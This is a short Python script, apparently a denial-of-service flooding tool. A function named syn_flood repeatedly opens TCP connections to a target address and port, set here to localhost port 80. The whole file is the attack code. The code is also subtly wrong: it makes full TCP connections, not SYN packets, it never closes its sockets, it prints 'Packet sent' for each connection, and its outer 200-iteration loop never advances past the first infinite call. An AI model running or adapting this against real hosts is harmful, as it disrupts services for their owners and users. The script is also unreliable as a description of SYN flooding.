import socket
import random

target_ip = "127.0.0.1"
target_port = 80

def syn_flood():
    while True:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        try:
            s.connect((target_ip, target_port))
            print("Packet sent")
        except:
            pass

for i in range(200):
    syn_flood()